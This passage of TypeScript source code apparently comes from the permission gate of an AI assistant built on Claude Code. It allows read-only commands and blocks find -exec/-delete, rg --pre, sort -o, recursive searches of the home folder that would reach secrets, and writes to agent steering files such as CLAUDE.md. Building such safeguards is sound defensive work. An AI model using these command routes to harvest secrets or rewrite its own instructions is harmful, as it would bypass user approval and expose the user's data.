    return !args.some((arg) => /^-(delete|exec|execdir|ok|okdir|fprint|fprintf|fls)/.test(arg));
  }
  if (program === "defaults") {
    return args[0] === "read" || args[0] === "domains";
  }
  if (program === "sort") {
    return !args.some((arg) => /^-[^-]*o/.test(arg) || /^--(o|c)/.test(arg));
  }
  if (program === "rg") {
    return !args.some((arg) => arg.startsWith("--pre")) && !pathArgs(args).some(coversHome);
  }
  if (program === "grep") {
    const recursive = args.some((arg) => /^-[^-]*[rR]/.test(arg) || arg.startsWith("--recursive") || arg.startsWith("--dereference-recursive"));
    return !recursive || !pathArgs(args).some(coversHome);
  }
  if (program === "file") {
    return !args.some((arg) => /^-[^-]*C/.test(arg) || arg.startsWith("--compile"));
  }
  if (program === "pmset") {
    return args[0] === "-g";
  }
  if (program === "top") {
    return args.includes("-l");
  }
  return true;
}

/**
 * @param args A search command's arguments.
 * @returns The ones that aren't flags: the pattern and the places to search.
 */
function pathArgs(args: string[]): string[] {
  return args.filter((arg) => !arg.startsWith("-"));
}

/**
 * @param path A path, maybe starting with ~.
 * @returns Whether it is the home folder or a folder above it, so searching it would reach every secret in it.
 */
function coversHome(path: string): boolean {
  const home = homedir();
  const full = resolve(path === "~" || path.startsWith("~/") ? `${home}${path.slice(1)}` : path);
  const below = relative(full, home);
  return below === "" || (!below.startsWith("..") && !isAbsolute(below));
}

/**
 * @param toolName The tool.
 * @param input Its input.
 * @param workspaceDir RyanBot's folder.
 * @returns Whether it writes a note inside RyanBot's own folder (its memory), which needs no card: a visible .md file,
 * not a file that steers RyanBot or Claude Code (STEERING_FILE) at any depth, that stays inside the folder once links
 * are followed.
 */
function writesInside(toolName: string, input: Record<string, unknown>, workspaceDir: string): boolean {
  if (!FILE_TOOLS.has(toolName)) {
    return false;
  }
  const path = String(input.file_path ?? input.notebook_path ?? "");
  if (path === "" || !isAbsolute(path) || !path.endsWith(".md")) {
    return false;
  }
  const inside = relative(resolve(workspaceDir), resolve(path));
  if (inside === "" || inside.startsWith("..") || isAbsolute(inside)) {
    return false;
  }
  const segments = inside.split(sep);
  // Claude Code also reads CLAUDE.md, CLAUDE.local.md and AGENTS.md in any folder below where it runs.
  if (segments.some((segment) => segment === ".." || segment.startsWith(".") || STEERING_FILE.test(segment))) {
    return false;
  }
  return reallyInside(resolve(path), workspaceDir);
}

/**
 * Follows links: the file (or the nearest folder above it that exists) must really be inside RyanBot's folder, so a
 * link inside the folder can't point a write somewhere else.
 * @param path The file's full path.
 * @param workspaceDir RyanBot's folder.
 * @returns Whether it is.
 */
function reallyInside(path: string, workspaceDir: string): boolean {
  try {
    let probe = path;
    while (!exists(probe)) {
      probe = dirname(probe);
    }
    const inside = relative(realpathSync(workspaceDir), realpathSync(probe));
    return !inside.startsWith("..") && !isAbsolute(inside);
  } catch {
    return false;
  }
}

/**
 * @param path A path.
 * @returns Whether something is there, counting a link that points nowhere (which realpath then refuses).
 */
function exists(path: string): boolean {
  try {
    lstatSync(path);
    return true;
  } catch {
    return false;
  }
}

/**
 * What an Allow card says: a short title and the details to check.
 * @param toolName The tool.
 * @param input Its input.
 * @returns The title and text.
 */
export function describePermission(toolName: string, input: Record<string, unknown>): { title: string; text: string } {
  if (toolName === "Bash") {
    const why = typeof input.description === "string" && input.description.trim() !== "" ? `: ${input.description.trim()}` : "";
    return { title: `Run a command${why}`, text: String(input.command ?? "") };
  }
  if (toolName === "Write") {
    return { title: `Write ${shortPath(String(input.file_path ?? ""))}`, text: clip(String(input.content ?? ""), 3_000) };
  }
  if (toolName === "Edit" || toolName === "MultiEdit") {
    const edits = Array.isArray(input.edits) ? (input.edits as Record<string, unknown>[]) : [input];
    const diff = edits.map((edit) => `- ${String(edit.old_string ?? "").split("\n").join("\n- ")}\n+ ${String(edit.new_string ?? "").split("\n").join("\n+ ")}`);
    return { title: `Edit ${shortPath(String(input.file_path ?? ""))}`, text: clip(diff.join("\n\n"), 3_000) };
  }
  if (toolName === "NotebookEdit") {
    return { title: `Edit ${shortPath(String(input.notebook_path ?? ""))}`, text: clip(String(input.new_source ?? ""), 3_000) };
  }
  if (FILE_READ_TOOLS.has(toolName)) {
    return { title: `Read ${shortPath(String(input.file_path ?? input.notebook_path ?? input.path ?? input.pattern ?? ""))}`, text: inputJson(input) };
  }
  return { title: `Use ${toolTitle(toolName)}`, text: inputJson(input) };
}

/**
 * A tool's input as JSON the card can lay out as fields. Long values are shortened inside it rather than the JSON
 * being cut off, so it still parses; only a huge input falls back to plain cut-off text.
 * @param input The tool's input.
 * @returns Indented JSON.
 */
function inputJson(input: Record<string, unknown>): string {
  const json = JSON.stringify(input, (_key, value: unknown) => (typeof value === "string" ? clip(value, 2_000) : value), 2);
  return json.length > 12_000 ? clip(json, 12_000) : json;
}

/**
 * The line shown under a reply for a tool it used, or null for housekeeping that isn't worth a line.
 * @param toolName The tool.
 * @param input Its input.
 * @param outcome How it ended: done, failed, or turned down by you.
 * @returns The label.
 */
export function stepLabel(toolName: string, input: Record<string, unknown>, outcome: "done" | "failed" | "denied"): string | null {
  if (["ToolSearch", "TodoWrite", "BashOutput", "KillShell"].includes(toolName) || toolName.startsWith(`mcp__${SERVER_NAME}__`)) {
    return null;
  }
  const label = describeStep(toolName, input);
  const suffix = outcome === "failed" ? " (failed)" : outcome === "denied" ? " (not allowed)" : "";
  return `${label}${suffix}`;
}

/**
 * @param toolName The tool.
 * @param input Its input.
 * @returns What the step did, in a few words.
 */
function describeStep(toolName: string, input: Record<string, unknown>): string {
  switch (toolName) {
    case "Bash":
      return `Ran ${clip(String(input.command ?? ""), 90)}`;
    case "Read":
      return `Read ${shortPath(String(input.file_path ?? ""))}`;
    case "Glob":
    case "Grep":
      return `Searched files for ${clip(String(input.pattern ?? ""), 60)}`;
    case "LS":
      return `Listed ${shortPath(String(input.path ?? ""))}`;
    case "WebSearch":
      return `Searched the web for ${clip(String(input.query ?? ""), 70)}`;
    case "WebFetch":
      return `Read ${clip(String(input.url ?? ""), 80)}`;
    case "Write":
      return `Wrote ${shortPath(String(input.file_path ?? ""))}`;
    case "Edit":
    case "MultiEdit":
      return `Edited ${shortPath(String(input.file_path ?? ""))}`;
    case "NotebookEdit":
      return `Edited ${shortPath(String(input.notebook_path ?? ""))}`;
    default:
      return toolTitle(toolName);
  }
}

/**
 * A tool's name in plain words: "Gmail: search threads", "Browser: click".
 * @param toolName The tool.
 * @returns The title.
 */
export function toolTitle(toolName: string): string {
  const parts = /^mcp__(.+?)__(.+)$/.exec(toolName);
  if (!parts) {
    return toolName;
  }
  const server = parts[1] === "playwright" ? "Browser" : parts[1] === CHROME_SERVER ? "Chrome" : parts[1].replace(/^claude_ai_/, "").replace(/_/g, " ");
  const tool = parts[2]
    .replace(/^browser_/, "")
    .replace(/_mcp$/, "")
    .replace(/([a-z])([A-Z])/g, "$1 $2")
    .replace(/_/g, " ")
    .toLowerCase();
  return `${server}: ${tool}`;
}

/**
 * @param path A path.
 * @returns It with the home folder written as ~.
 */
export function shortPath(path: string): string {
  const home = homedir();
  return path === home || path.startsWith(`${home}/`) ? `~${path.slice(home.length)}` : path;
}

/**
 * @param text Some text.
 * @param limit The most characters kept.
 * @returns It, cut with "…" when longer.
 */
function clip(text: string, limit: number): string {
  const flat = limit < 200 ? text.replace(/\s+/g, " ").trim() : text;
  return flat.length > limit ? `${flat.slice(0, limit - 1)}…` : flat;
}
